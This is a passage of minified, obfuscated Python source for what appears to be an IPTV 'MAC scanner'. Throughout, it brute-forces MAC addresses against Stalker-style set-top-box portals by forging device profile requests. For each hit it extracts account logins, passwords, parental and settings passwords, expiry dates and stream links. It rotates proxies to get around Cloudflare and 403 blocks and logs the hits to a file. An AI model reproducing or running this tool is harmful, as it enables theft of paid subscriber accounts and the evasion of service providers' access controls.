		if D.status_code==302:A='ⒺⓍⒾⓈⓉⓈ ✅'
	except:A=BX
	return A
A5=0
def Bg(playerlink,mac,token,user_agent):
	H=A;T=0;B=A;J=0
	while W:
		try:O=AG.get(playerlink,headers=o(mac,token,user_agent),proxies=p(),timeout=3,verify=K);B=C(O.text);break
		except:
			if not BH==Z:
				J+=1
				if J==3:break
	L=A;Q=A;M=A;F=A;G=A
	if'active_cons'in B:
		L=B.split('active_cons":')[1].split(s)[0].replace(P,A);R=B.split('max_connections":')[1].split(s)[0].replace(P,A);V=B.split('status":')[1].split(s)[0].replace(P,A)
		try:Q=B.split('timezone":"')[1].split('",')[0].replace(A7,I)
		except:pass
		S=B.split('url":')[1].split(s)[0].replace(P,A);N=B.split('port":')[1].split(s)[0].replace(P,A);F=B.split('username":')[1].split(s)[0].replace(P,A);G=B.split('password":')[1].split(s)[0].replace(P,A);D=B.split('exp_date":')[1].split(s)[0].replace(P,A)
		try:M=B.split('message":"')[1].split(s)[0].replace(P,A).encode(d).decode(BW).replace(A7,I)
		except:pass
		if D==BY:D=CG
		else:D=B6.datetime.fromtimestamp(U(D)).strftime(BV)
		H=f"""
╭───────────────🔹 Player API Info 🔹───────────────╮
├ 💬 Message: {M}
├ 🌐 Host URL: http://{E}/c/
├ 🌐 Real URL: http://{S}:{N}/c/
├ 🔢 Port: {N}
├ 👤 User: {F}
├ 🔑 Password: {G}
├ ⏳ Expiration: {D}
├ 🔗 Active Connections: {L}
├ 🔗 Max Connections: {R}
╰───────────────────────────────────────────────────╯
"""
	return H,F,G
def Cn(link,cid):
	C=0;A=BZ
	try:
		B=AG.get(link,headers=Bh(),timeout=10,allow_redirects=K,stream=W)
		if B.status_code==302:A='𝙑𝙋𝙉「 𝙐𝙉𝙇𝙊𝘾𝙆𝙀𝘿 」🟢'
	except:A=BZ
	return A
def Co(cid):
	A=cid;B=J+Q+E+I+D+'?type=itv&action=create_link&cmd=ffmpeg%20http://localhost/ch/'+C(A)+'_&series=&forced_storage=0&disable_ad=0&download=0&force_ch_link_check=0&JsHttpRequest=1-xml'
	if D==V:F=J+Q+E+I+D+'?type=itv&action=create_link&cmd=ffrt%20http://localhost/ch/'+C(A)+'&series=&forced_storage=0&disable_ad=0&download=0&force_ch_link_check=0&JsHttpRequest=1-xml';F=J+Q+E+I+D+'?type=itv&action=create_link&cmd=ffrt%20http:///ch/'+C(A)+'&&series=&forced_storage=0&disable_ad=0&download=0&force_ch_link_check=0&JsHttpRequest=1-xml'
	return C(B)
def Bh():A={'Icy-MetaData':Z,A8:C6,A9:'identity','Host':E,AA:'*/*','Range':'bytes=0-',AB:'close'};return A
def Cp(mac,trh):
	if M==BO:
		A=M+'/sounds/hit1.mp3';D=pathlib.Path(A)
		try:
			if D.exists():F=A;Cf.mediaPlay(F)
		except:pass
	B(AN+C(E)+AN+C(mac)+AN+C(trh)+'          ')
def Cq(fyz):A=fyz.encode(d).decode(BW).replace(A7,I);return A
def S(veri,vr):
	B=A
	try:B=veri.split(P+C(vr)+'":"')[1];B=B.split(P)[0];B=B.replace(P,A);B=Cq(B)
	except:pass
	return C(B)
def Bi(veri,vr):B=veri.split(C(vr)+'":"')[1];B=B.split(P)[0];B=B.replace(P,A);return C(B)
import datetime as B6,time as O,hashlib as t,urllib
def Bj(mac,random):
	M='&device_id2=';K=random;H=mac;A=H.upper();A=urllib.parse.quote(A);N=t.md5(H.encode(d)).hexdigest();P=N.upper();B=P[:13];R=t.sha256(H.encode(d)).hexdigest();F=R.upper();S=t.sha256(B.encode(d)).hexdigest();X=S.upper();T=B+H;U=t.sha256(T.encode(d)).hexdigest();W=U.upper();G=J+Q+E+I+D+'?action=get_profile&type=stb&&sn=&device_id=&device_id2='
	if D==V:
		L=O.time();G=J+Q+E+I+D+'?type=stb&action=get_profile&hd=1&ver=ImageDescription:%200.2.18-r22-pub-270;%20ImageDate:%20Tue%20Dec%2019%2011:33:53%20EET%202017;%20PORTAL%20version:%205.6.6;%20API%20Version:%20JS%20API%20version:%20328;%20STB%20API%20version:%20134;%20Player%20Engine%20version:%200x566&num_banks=2&sn='+B+'&stb_type=MAG270&client_type=STB&image_version=0.2.18&video_out=hdmi&device_id='+F+M+F+'&signature=OaRqL9kBdR5qnMXL+h6b+i8yeRs9/xWXeKPXpI48VVE=&auth_second_step=1&hw_version=1.7-BD-00&not_valid_token=0&metrics=%7B%22mac%22%3A%22'+A+'%22%2C%22sn%22%3A%22'+B+'%22%2C%22model%22%3A%22MAG270%22%2C%22type%22%3A%22STB%22%2C%22uid%22%3A%22BB340DE42B8A3032F84F5CAF137AEBA287CE8D51F44E39527B14B6FC0B81171E%22%2C%22random%22%3A%22'+K+'%22%7D&hw_version_2=85a284d980bbfb74dca9bc370a6ad160e968d350&timestamp='+C(L)+'&api_signature=262&prehash=efd15c16dc497e0839ff5accfdc6ed99c32c4e2a&JsHttpRequest=1-xml'
		if AK==r:G=J+Q+E+I+D+'?type=stb&action=get_profile&hd=1&ver=ImageDescription: 0.2.18-r14-pub-250; ImageDate: Fri Jan 15 15:20:44 EET 2016; PORTAL version: 5.5.0; API Version: JS API version: 328; STB API version: 134; Player Engine version: 0x566&num_banks=2&sn='+B+'&stb_type=MAG254&image_version=218&video_out=hdmi&device_id='+F+M+F+'&signature='+W+'&auth_second_step=1&hw_version=1.7-BD-00&not_valid_token=0&client_type=STB&hw_version_2=7c431b0aec69b2f0194c0680c32fe4e3&timestamp='+C(L)+'&api_signature=263&metrics={\\"mac\\":\\"'+A+'\\",\\"sn\\":\\"'+B+'\\",\\"model\\":\\"MAG254\\",\\"type\\":\\"STB\\",\\"uid\\":\\"'+F+'\\",\\"random\\":\\"'+K+'\\"}&JsHttpRequest=1-xml'
		if AK==Z:G=J+Q+E+I+D+'?action=get_profile&mac="+macs+"&type=stb&hd=1&sn=&stb_type=MAG250&client_type=STB&image_version=218&device_id=&hw_version=1.7-BD-00&hw_version_2=1.7-BD-00&auth_second_step=1&video_out=hdmi&num_banks=2&metrics=%7B%22mac%22%3A%22"+macs+"%22%2C%22sn%22%3A%22%22%2C%22model%22%3A%22MAG250%22%2C%22type%22%3A%22STB%22%2C%22uid%22%3A%22%22%2C%22random%22%3A%22null%22%7D&ver=ImageDescription%3A%200.2.18-r14-pub-250%3B%20ImageDate%3A%20Fri%20Jan%2015%2015%3A20%3A44%20EET%202016%3B%20PORTAL%20version%3A%205.6.1%3B%20API%20Version%3A%20JS%20API%20version%3A%20328%3B%20STB%20API%20version%3A%20134%3B%20Player%20Engine%20version%3A%200x566'
	if Bl=='real'or D==B2:G=J+Q+E+I+D+'?&action=get_profile&mac='+A+'&type=stb&hd=1&sn=&stb_type=MAG250&client_type=STB&image_version=218&device_id=&hw_version=1.7-BD-00&hw_version_2=1.7-BD-00&auth_second_step=1&video_out=hdmi&num_banks=2&metrics=%7B%22mac%22%3A%22'+A+'%22%2C%22sn%22%3A%22%22%2C%22model%22%3A%22MAG250%22%2C%22type%22%3A%22STB%22%2C%22uid%22%3A%22%22%2C%22random%22%3A%22null%22%7D&ver=ImageDescription%3A%200.2.18-r14-pub-250%3B%20ImageDate%3A%20Fri%20Jan%2015%2015%3A%20EET%202016%3B%20PORTAL%20version%3A%205.6.1%3B%20API%20Version%3A%20JS%20API%20version%3A%20328%3B%20STB%20API%20version%3A%20134%3B%20Player%20Engine%20version%3A%200x566'
	return G
def Cr():
	BM='stream_id';BL='country_name": "';BJ='Unavailable 🏴\u200d☠️';BI='movie/';BH=' Unlimited';BG='{"js":{"id":';BF='random';Al='ffmpeg ';Ak='end_date';Aj='phone';AN='cmd":"';global Ao,An,Ap,Aq,AZ,A5,Ar,AH,DI,j,AJ;global AD,A4,AE,AF;AZ+=1;B(f"[1;34m[Thread Check] Thread {AZ} starting XD function.[0m")
	for Bm in Ad(k):
		try:
			T=Y.choice(Cc)
			if A1==Ai:H=Cz()
			else:
				Am=re.search(Cy,D0(),re.IGNORECASE)
				if Am:H=Am.group()
				else:continue
			H=H.upper();As=BK(n/k*100,2);d=f"{J}://{E}/{D}?type=stb&action=handshake&token=&prehash=false&JsHttpRequest=1-xml";a=L.Session();l=p();G=b
			try:
				G=a.get(d,headers=Az(E,H,T),proxies=l,timeout=3)
				if'cloudflare'in G.text.lower():
					B(f"[1;33m[Protection] Cloudflare protection detected for {H}.[0m");G=Cd(d,Az(E,H,T),l)
					if not G:B(f"[1;31m[Protection] Unable to bypass Cloudflare for {H}. Skipping...[0m");continue
				if G.status_code==403:
					B(f"[1;33m[Bypass] Rilevato 403 Forbidden per {H}, tentativo di bypass...[0m");At=AX();AO=Az(E,H,T);AO[Ah]=At;AO[C4]=At;BN=M+BS
					try:
						with x(BN,'r')as BO:Au=[A.strip()for A in BO if A.strip()]
						if Au:
							Av=K
							for Aw in Ad(3):
								AP=Y.choice(Au);Ax={g:f"http://{AP}",y:f"http://{AP}"}
								try:
									B(f"[1;34m[Proxy] MAC: {H} - Tentativo {Aw+1}/3 con: {AP}[0m");AQ=a.get(d,headers=AO,proxies=Ax,timeout=5,verify=K)
									if AQ.status_code!=403:B(f"[1;32m[Bypass] Riuscito per {H}! Nuovo status: {AQ.status_code}[0m");l=Ax;G=AQ;Av=W;break
									else:B(f"[1;31m[Bypass] Tentativo {Aw+1} fallito - Ancora 403[0m")
								except N as BP:B(f"[1;31m[Proxy Error] {C(BP)[:100]}...[0m");continue
							if not Av:B(f"[1;31m[Bypass] Tutti i tentativi di bypass falliti per {H}[0m")
						else:B(f"[1;33m[Proxy] Nessun proxy disponibile nel file. Impossibile bypassare 403.[0m")
					except N as s:B(f"[1;31m[Error] Errore nel caricamento proxy: {C(s)[:100]}...[0m")
				Be(H,AZ,n,A5,G.status_code,As,T)
				if G.status_code==404:O.sleep(.1)
			except N as s:
				l=p()
				try:
					G=a.get(d,headers=Az(E,H,T),proxies=l,timeout=3);Be(H,AZ,n,A5,G.status_code,As,T)
					if G.status_code==404:O.sleep(.1)
				except N as s:AJ+=1;continue
			F=C(G.text);AR=A
			if'token":"'not in F:Ar='\x1b[35m';a.close();continue
			Ar=BT;e=Bi(F,'token')
			if BF in F:AR=Bi(F,BF)
			try:G=a.get(Bj(H,AR),headers=o(H,e,T),proxies=l,timeout=3)
			except N as s:
				l=p()
				try:G=a.get(Bj(H,AR),headers=o(H,e,T),proxies=l,timeout=3)
				except N as s:AJ+=1;continue
			F=C(G.text);AB=BY;AC=A;AS=A;Ay=A;AT=A;A_=A;B0=A;B1=A;B2=A;B3=A;AU=A;B4=A;z=A;B5=A
			try:
				if BG in F:AB=F.split(BG)[1];AB=C(AB.split(',"name')[0])
			except:pass
			try:AC=C(S(F,'ip'))
			except:pass
			try:z=C(S(F,'expires'))
			except:pass
			if AB==BY and z==A and Bk==A:continue
			if D==V:
				if'login":"'in F:
					AS=C(S(F,'login'));Ay=C(S(F,'parent_password'));AT=C(S(F,'password'));A_=C(S(F,'stb_type'));B0=C(S(F,'tariff_plan_id'));B1=C(S(F,'comment'));B2=C(S(F,C3));B3=C(S(F,'settings_password'));AU=C(S(F,'expire_billing_date'));B5=C(S(F,'ls'))
					try:B4=C(S(F,'max_online'))
					except:pass
			d=f"{J}://{E}/{D}?type=account_info&action=get_main_info&JsHttpRequest=1-xml"
			try:G=a.get(d,headers=o(H,e,T),proxies=l,timeout=3)
			except:
				l=p()
				try:G=a.get(d,headers=o(H,e,T),proxies=l,timeout=3)
				except:AJ+=1;continue
			F=C(G.text)
			if F.count(Aj)==0 and F.count(Ak)==0 and z==A and AU==A:continue
			B7=A;B8=A;R=A;B9=A
			if D==V:
				try:B7=C(S(F,'fname'))
				except:pass
				try:B8=C(S(F,'tariff_plan'))
				except:pass
				try:B9=C(S(F,'created'))
				except:pass
			if Aj in F:R=C(S(F,Aj))
			if Ak in F:R=C(S(F,Ak))
			if R==A:
				if z!=A:R=z
			try:R=B6.datetime.fromtimestamp(U(R)).strftime(BV)
			except:pass
			AG=A;A0=b;A6=R
			if A2(R,C)and(R.lower().startswith('un')or'unlimit'in R.lower()):AG=BH;A6=CG
			elif A2(R,C)and R.strip()and not R.isdigit():
				try:A0=Bq(R);AG=f"{A0} Days";BQ=R.split(' ')[0];A6=f"{BQ} ({AG})"
				except Bs as s:B(f"[1;31m[Date Error] Could not parse date for {H}: '{R}' - {s}[0m")
			else:B(f"[1;33m[Warning] Invalid or non-standard expiration date for {H}: {R}[0m")
			d=f"{J}://{E}/{D}?type=itv&action=get_all_channels&force_ch_link_check=&JsHttpRequest=1-xml";A3='1842'
			try:
				G=a.get(d,headers=o(H,e,T),proxies=p(),timeout=3);F=C(G.text)
				if'total'in F:A3=C(G.text).split('ch_id":"')[5].split(P)[0]
				if D==V:A3=C(G.text).split('id":"')[5].split(P)[0]
			except:pass
			f=A;h=A;i=A;AI=A;AV=A;t=E
			if z!=A:
				d=f"{J}://{E}/{D}?action=get_ordered_list&type=vod&p=1&JsHttpRequest=1-xml"
				try:
					G=a.get(d,headers=o(H,e,T),proxies=p(),timeout=3);F=C(G.text)
					if'cmd'in F:
						BR=S(F,'cmd');d=f"{J}://{E}/{D}?type=vod&action=create_link&cmd={BR}&series=&forced_storage=&disable_ad=0&download=0&force_ch_link_check=0&JsHttpRequest=1-xml";G=a.get(d,headers=o(H,e,T),proxies=p(),timeout=3);F=C(G.text)
						if AN in F:i=F.split(AN)[1].split(P)[0].replace(A7,I);f=C(i.replace(BI,A).split(I)[3]);t=f"http://{i.split(Q)[1].split(I)[0]}/c/";h=C(i.replace(BI,A).split(I)[4]);A3=S(F,'id');AI=f"http://{t.replace(c,A).replace(X,A)}/get.php?username={f}&password={h}&type=m3u_plus&output=m3u8";AV=f"http://{E.replace(c,A).replace(X,A)}/get.php?username={f}&password={h}&type=m3u_plus&output=m3u8"
				except:pass
			Cp(H,A6);A5+=1;AH='\x1b[1;36m'
			if f==A:
				try:
					G=a.get(Co(A3),headers=o(H,e,T),proxies=p(),timeout=3,verify=K);F=C(G.text)
					if Al in F:i=F.split(Al)[1].split(P)[0].replace(A7,I)
					elif AN in F:i=F.split(AN)[1].split(P)[0].replace(A7,I);f=AS;h=AT;t=f"http://{i.split(Q)[1].split(I)[0]}/c/"
					if Al in F:
						f=C(i.replace('live/',A).split(I)[3]);h=C(i.replace('live/',A).split(I)[4])
						if t==E:t=f"http://{i.split(Q)[1].split(I)[0]}/c/"
					AI=f"http://{t.replace(c,A).replace(X,A)}/get.php?username={f}&password={h}&type=m3u_plus&output=m3u8";AV=f"http://{E.replace(c,A).replace(X,A)}/get.php?username={f}&password={h}&type=m3u_plus&output=m3u8"
				except:pass
			A8=A
			if i!=A:
				try:A8=Cn(i,A3)
				except:pass
			AK=A;AL=A
			if AI!=A:
				AW=f"http://{t.replace(c,A).replace(X,A)}/player_api.php?username={f}&password={h}";AY=t.replace(c,A).replace(X,A);AK,Aa,Ab=Bg(AW,H,e,T);AL=Bf(A3,Aa,Ab,AY)
				if AK==A:AW=f"http://{E.replace(c,A).replace(X,A)}/player_api.php?username={f}&password={h}";AY=E.replace(c,A).replace(X,A);AK,Aa,Ab=Bg(AW,H,e,T);AL=Bf(A3,Aa,Ab,AY)
			if AL==BX:Ao+=1
			else:An+=1
			if A8==BZ or A8=='Invalid Opps'or A8=='  ':Aq+=1
			else:Ap+=1
			Ac=A
			if AC!=A:Ac=Ct(AC)
			else:Ac='No Client IP'
			Ae=A;AM=BJ
			try:
				BU=f"http://ipleak.net/json/{AC}";G=a.get(BU,timeout=7,verify=K);F=C(G.text)
				if BL in F:
					Ae=F.split(BL)[1].split(P)[0];AM=Ae
					if AM==A:AM=BJ
			except:pass
			BA=A;BB=A;BD=A
			try:BW=f"http://{E}/player_api.php?username={f}&password={h}&action=get_live_streams";G=a.get(BW,timeout=15,verify=K);F=C(G.text);BA=C(F.count(BM));Ba=f"http://{E}/player_api.php?username={f}&password={h}&action=get_vod_streams";G=a.get(Ba,timeout=15,verify=K);F=C(G.text);BB=C(F.count(BM));Bb=f"http://{E}/player_api.php?username={f}&password={h}&action=get_series";G=a.get(Bb,timeout=15,verify=K);F=C(G.text);BD=C(F.count('series_id'))
			except:pass
			u=A;v=A;w=A;Af=f"{J}://{E}/{D}?action=get_genres&type=itv&JsHttpRequest=1-xml"
			if z!=A:Af=f"{J}://{E}/{D}?type=itv&action=get_genres&JsHttpRequest=1-xml"
			if D==V:Af=f"{J}://{E}/{D}?type=itv&action=get_genres&JsHttpRequest=1-xml"
			Bc=f"{J}://{E}/{D}?action=get_categories&type=vod&JsHttpRequest=1-xml";Bd=f"{J}://{E}/{D}?action=get_categories&type=series&JsHttpRequest=1-xml"
			if m==Z or m==r:A9=Af;AA='⍟';u=list(A9,H,e,AA,T);u=u.upper();u=u.replace('«»',A);u=BC(u)
			if m==r:A9=Bc;AA='⍟';v=list(A9,H,e,AA,T);v=v.upper();v=v.replace('«»',A);v=BC(v);A9=Bd;AA='⍟';w=list(A9,H,e,AA,T);w=w.upper();w=w.replace('«»',A);w=BC(w)
			Ck(H,A6,t,AI,AV,AL,A8,Ac,u,v,w,AK,B7,B8,B5,AS,AT,B0,B9,AU,B4,Ay,A_,B1,B2,B3,AM,Ae,BA,BB,BD)
			if A5>0:
				Bh={'mac':H,C9:A6};AD.append(Bh)
				if q(AD)>3:AD.pop(0)
				Ag=K;BE=K
				if AG==BH:AE+=1;BE=W
				elif A0 is not b:
					if A0<0:A4+=1;Ag=W
				elif A2(R,C)and'(-'in R:A4+=1;Ag=W
				if not BE and not Ag:
					if A0 is not b and A0>=0 or A0 is b and A2(R,C)and R.strip():AF+=1
		except N as s:
			AJ+=1;B(f"[1;31m[Thread Error] {s}[0m")
			with x(M+'thread_errors.log','a')as Bl:Bl.write(f"{O.strftime('%Y-%m-%d %H:%M:%S')} - Error in thread: {s}\n")
import re
Cs={'EU':'🇪🇺','DE':'🇩🇪','DZ':'🇩🇿','LU':'🇱🇺','PT':'🇵🇹','AZ':'🇦🇿','AM':'🇦🇲','AG':'🇦🇬','AO':'🇦🇴','AL':'🇦🇱','AD':'🇦🇩','TR':'🇹🇷','PL':'🇵🇱','RU':'🇷🇺','HR':'🇭🇷','BA':'🇧🇦','MK':'🇲🇰','RS':'🇷🇸','SL':'🇸🇱','EX-YU':CH,'EXYU':CH,'IE':'🇮🇪','BO':'🇧🇴','BG':'🇧🇬','NO':'🇳🇴','SG':'🇸🇬','FI':'🇫🇮','CZ':'🇨🇿','MY':'🇲🇾','PH':'🇵🇭','QA':'🇶🇦','CH':'🇨🇭','EC':'🇪🇨','PA':'🇵🇦','PE':'🇵🇪','CL':'🇨🇱','IL':'🇮🇱','KE':'🇰🇪','ZA':'🇿🇦','KR':'🇰🇷','GB':'🇬🇧','UK':'🇬🇧','TW':'🇹🇼','VN':'🇻🇳','AR':'🇦🇪','CA':'🇨🇦','DK':'🇩🇰','AT':'🇦🇹','BE':'🇧🇪','NL':'🇳🇱','SE':'🇸🇪','IT':'🇮🇹','ES':'🇪🇸','FR':'🇫🇷','GR':'🇬🇷','HU':'🇭🇺','RO':'🇷🇴','AU':'🇦🇺','BR':'🇧🇷','CHN':'🇨🇳','IND':'🇮🇳','JPN':'🇯🇵','MEX':'🇲🇽','NZL':'🇳🇿','SAU':'🇸🇦','THA':'🇹🇭','ARE':'🇦🇪','AFG':'🇦🇫','COL':'🇨🇴','EGY':'🇪🇬','IDN':'🇮🇩','NGA':'🇳🇬','USA':'🇺🇸','BS':'🇧🇸','BHR':'🇧🇭','BGD':'🇧🇩','BRB':'🇧🇧','BLR':'🇧🇾','BLZ':'🇧🇿','BEN':'🇧🇯','BTN':'🇧🇹','BWA':'🇧🇼','BRN':'🇧🇳','BFA':'🇧🇫','BDI':'🇧🇮','KHM':'🇰🇭','CMR':'🇨🇲','CAF':'🇨🇫','TCD':'🇹🇩','COM':'🇰🇲','COG':'🇨🇬','COD':'🇨🇩','CRI':'🇨🇷','CUB':'🇨🇺','CYP':'🇨🇾','DJI':'🇩🇯','DMA':'🇩🇲','DOM':'🇩🇴','TLS':'🇹🇱','SLV':'🇸🇻','GNQ':'🇬🇶','ERI':'🇪🇷','EST':'🇪🇪','ETH':'🇪🇹','FJI':'🇫🇯','GAB':'🇬🇦','GMB':'🇬🇲','GEO':'🇬🇪','GHA':'🇬🇭','GRD':'🇬🇩','GTM':'🇬🇹','GIN':'🇬🇳','GNB':'🇬🇼','GUY':'🇬🇾','HTI':'🇭🇹','HND':'🇭🇳','ISL':'🇮🇸','IRN':'🇮🇷','IRQ':'🇮🇶','CIV':'🇨🇮','JAM':'🇯🇲','JOR':'🇯🇴','KAZ':'🇰🇿','KIR':'🇰🇮','KWT':'🇰🇼','KGZ':'🇰🇬','LAO':'🇱🇦','LVA':'🇱🇻','LBN':'🇱🇧','LSO':'🇱🇸','LBR':'🇱🇷','LBY':'🇱🇾','LIE':'🇱🇮','LTU':'🇱🇹','MDG':'🇲🇬','MWI':'🇲🇼','MDV':'🇲🇻','MLI':'🇲🇱','MLT':'🇲🇹','MHL':'🇲🇭','MRT':'🇲🇷','MUS':'🇲🇺','FSM':'🇫🇲','MDA':'🇲🇩','MCO':'🇲🇨','MNG':'🇲🇳','MNE':'🇲🇪','MAR':'🇲🇦','MOZ':'🇲🇿','MMR':'🇲🇲','NAM':'🇳🇦','NRU':'🇳🇷','NPL':'🇳🇵','NIC':'🇳🇮','NER':'🇳🇪','OMN':'🇴🇲','PAK':'🇵🇰','PLW':'🇵🇼','PNG':'🇵🇬','PRY':'🇵🇾','RWA':'🇷🇼','KNA':'🇰🇳','LCA':'🇱🇨','VCT':'🇻🇨','WSM':'🇼🇸','SMR':'🇸🇲','STP':'🇸🇹','SEN':'🇸🇳','SYC':'🇸🇨','SVK':'🇸🇰','SVN':'🇸🇮','SLB':'🇸🇧','SOM':'🇸🇴','SSD':'🇸🇸','LKA':'🇱🇰','SDN':'🇸🇩','SUR':'🇸🇷','SWZ':'🇸🇿','SYR':'🇸🇾','TJK':'🇹🇯','TZA':'🇹🇿','TG':'🇹🇬','TON':'🇹🇴','TTO':'🇹🇹','TUN':'🇹🇳','TKM':'🇹🇲','UGA':'🇺🇬','UKR':'🇺🇦','URY':'🇺🇾','UZB':'🇺🇿','VUT':'🇻🇺','VAT':'🇻🇦','VEN':'🇻🇪','YEM':'🇾🇪','ZMB':'🇿🇲','ZWE':'🇿🇼','EUU':'🇪🇺','DEU':'🇩🇪','DZA':'🇩🇿','LUX':'🇱🇺','PRT':'🇵🇹','AZE':'🇦🇿','ARM':'🇦🇲','ATG':'🇦🇬','AGO':'🇦🇴','ALB':'🇦🇱','AND':'🇦🇩','TUR':'🇹🇷','POL':'🇵🇱','RUS':'🇷🇺','HRV':'🇭🇷','BIH':'🇧🇦','MKD':'🇲🇰','SRB':'🇷🇸','SLE':'🇸🇱','IRL':'🇮🇪','BOL':'🇧🇴','BGR':'🇧🇬','NOR':'🇳🇴','SGP':'🇸🇬','FIN':'🇫🇮','CZE':'🇨🇿','MYS':'🇲🇾','PHL':'🇵🇭','QAT':'🇶🇦','CHE':'🇨🇭','ECU':'🇪🇨','PAN':'🇵🇦','PER':'🇵🇪','CHL':'🇨🇱','ISR':'🇮🇱','KEN':'🇰🇪','ZAF':'🇿🇦','KOR':'🇰🇷','GBR':'🇬🇧','TWN':'🇹🇼','VNM':'🇻🇳','ARG':'🇦🇷','CAN':'🇨🇦','DNK':'🇩🇰','AUT':'🇦🇹','BEL':'🇧🇪','NLD':'🇳🇱','SWE':'🇸🇪','ITA':'🇮🇹','ESP':'🇪🇸','FRA':'🇫🇷','GRC':'🇬🇷','HUN':'🇭🇺','ROU':'🇷🇴','AUS':'🇦🇺','BRA':'🇧🇷','CHN':'🇨🇳','IND':'🇮🇳','JPN':'🇯🇵','MEX':'🇲🇽','NZL':'🇳🇿','SAU':'🇸🇦','THA':'🇹🇭','ARE':'🇦🇪','AFG':'🇦🇫','COL':'🇨🇴','EGY':'🇪🇬','IDN':'🇮🇩','NGA':'🇳🇬','USA':'🇺🇸','BHS':'🇧🇸','BHR':'🇧🇭','BGD':'🇧🇩','BRB':'🇧🇧','BLR':'🇧🇾','BLZ':'🇧🇿','BEN':'🇧🇯','BTN':'🇧🇹','BWA':'🇧🇼','BRN':'🇧🇳','BFA':'🇧🇫','BDI':'🇧🇮','KHM':'🇰🇭','CMR':'🇨🇲','CAF':'🇨🇫','TCD':'🇹🇩','COM':'🇰🇲','COG':'🇨🇬','COD':'🇨🇩','CRI':'🇨🇷','CUB':'🇨🇺','CYP':'🇨🇾','DJI':'🇩🇯','DMA':'🇩🇲','DOM':'🇩🇴','TLS':'🇹🇱','SLV':'🇸🇻','GNQ':'🇬🇶','ERI':'🇪🇷','EST':'🇪🇪','ETH':'🇪🇹','FJI':'🇫🇯','GAB':'🇬🇦','GMB':'🇬🇲','GEO':'🇬🇪','GHA':'🇬🇭','GRD':'🇬🇩','GTM':'🇬🇹','GIN':'🇬🇳','GNB':'🇬🇼','GUY':'🇬🇾','HTI':'🇭🇹','HND':'🇭🇳','ISL':'🇮🇸','IRN':'🇮🇷','IRQ':'🇮🇶','CIV':'🇨🇮','JAM':'🇯🇲','JOR':'🇯🇴','KAZ':'🇰🇿','KIR':'🇰🇮','KWT':'🇰🇼','KGZ':'🇰🇬','LAO':'🇱🇦','LVA':'🇱🇻','LBN':'🇱🇧','LSO':'🇱🇸','LBR':'🇱🇷','LBY':'🇱🇾','LIE':'🇱🇮','LTU':'🇱🇹','MDG':'🇲🇬','MWI':'🇲🇼','MDV':'🇲🇻','MLI':'🇲🇱','MLT':'🇲🇹','MHL':'🇲🇭','MRT':'🇲🇷','MUS':'🇲🇺','FSM':'🇫🇲','MDA':'🇲🇩','MCO':'🇲🇨','MNG':'🇲🇳','MNE':'🇲🇪','MAR':'🇲🇦','MOZ':'🇲🇿','MMR':'🇲🇲','NAM':'🇳🇦','NRU':'🇳🇷','NPL':'🇳🇵','NIC':'🇳🇮','NER':'🇳🇪','OMN':'🇴🇲','PAK':'🇵🇰','PLW':'🇵🇼','PNG':'🇵🇬','PRY':'🇵🇾','RWA':'🇷🇼','KNA':'🇰🇳','LCA':'🇱🇨','VCT':'🇻🇨','WSM':'🇼🇸','SMR':'🇸🇲','STP':'🇸🇹','SEN':'🇸🇳','SYC':'🇸🇨','SVK':'🇸🇰','SVN':'🇸🇮','SLB':'🇸🇧','SOM':'🇸🇴','SSD':'🇸🇸','LKA':'🇱🇰','SDN':'🇸🇩','SUR':'🇸🇷','SWZ':'🇸🇿','SYR':'🇸🇾','TJK':'🇹🇯','TZA':'🇹🇿','TG':'🇹🇬','TON':'🇹🇴','TTO':'🇹🇹','TUN':'🇹🇳','TKM':'🇹🇲','UGA':'🇺🇬','UKR':'🇺🇦','URY':'🇺🇾','UZB':'🇺🇿','VUT':'🇻🇺','VAT':'🇻🇦','VEN':'🇻🇪','YEM':'🇾🇪','ZMB':'🇿🇲','ZWE':'🇿🇼'}
def BC(text):
	B='\\b';A=text
	for(C,D)in Cs.items():A=re.sub(B+re.escape(C)+B,D,A)
	return A
def Ct(ip):
	G='𝙽𝙾𝚃 𝙸𝙽𝚅𝙰𝙻𝙸𝙳';H='https://freegeoip.app/json/'+ip;L=A;D=G;B=A
	try:J=AG.get(H,timeout=7,verify=K);B=C(J.text)
	except:D=G
	if not'404 page'in B:
		if'country_name'in B:E=B.split('city":"')[1];E=E.split(P)[0];F=B.split('country_name":"')[1];F=F.split(P)[0];D=F+I+E
		else:D=G
	return D
import socket
E=CW
B()
Bk=A
D=Ag
Bl=A
Bm=Ag,'server/load.php',B2,V,CI,CJ,CK,CL,CM
Aa=0
for Cu in Bm:Aa=Aa+1;B(C(Aa)+'= '+C(Cu)+' ')
Aa=0
D=G('\n\x1b[0;94m  ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ 🏆✬╾╌╼              \x1b[0m\nType of Scan (1) = ')
if D=='0':D=G('Write Request:')
if D==A:D=Z
D=Bm[U(D)-1]
if D==CI:AK=r;D=V
if D==CJ:AK=Z;D=V
if D=='portal.php - No Ban':Bk='ban';D=Ag
J=g
if D==CK:Bl='real';D=Ag
if D==CL:D='portalstb/portal.php';J=g
if D==CM:D=V;J=y
B(D)
E=E.replace(Bz,A)
E=E.replace(c,A)
E=E.replace(X,A)
E=E.replace('/c',A)
E=E.replace(I,A)
E=E.replace(' ',A)
BB=0
Cv=M+'/hits/'+E.replace(H,'_').replace(I,A)+'_MACgabri.txt'
Aa=1
def Cw(hits):A=x(Cv,'a+',encoding=d);A.write(hits);A.close()
import urllib3 as AC,os as F
def BD():F.system(h if F.name==f else i)
BE='00:1A:79:','D4:CF:F9:','33:44:CF:','10:27:BE:','A0:BB:3E:','55:93:EA:','04:D6:AA:','11:33:01:','00:1C:19:','1A:00:6A:','1A:00:FB:','00:A1:79:','00:1B:79:','00:2A:79:','dc:9a:2f:'
A1=A
As=A
k=0
Bn=A
BF=A
At=A
Bo=A
Au=0
def Bp():
	P='\x1b[31m';global A1,As,Au,Bo,Bn,BF,At,k,Av,Aw,A6,T,BG;D=0;H=A
	if A1==A:N='\n\x1b[0;94m ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ              \x1b[0m\nSelect a Combo\xa0by number:';dir=M+'combo/';H='\n       \x1b[1;4;94;47m 0= Random combination)  \x1b[0m\n'
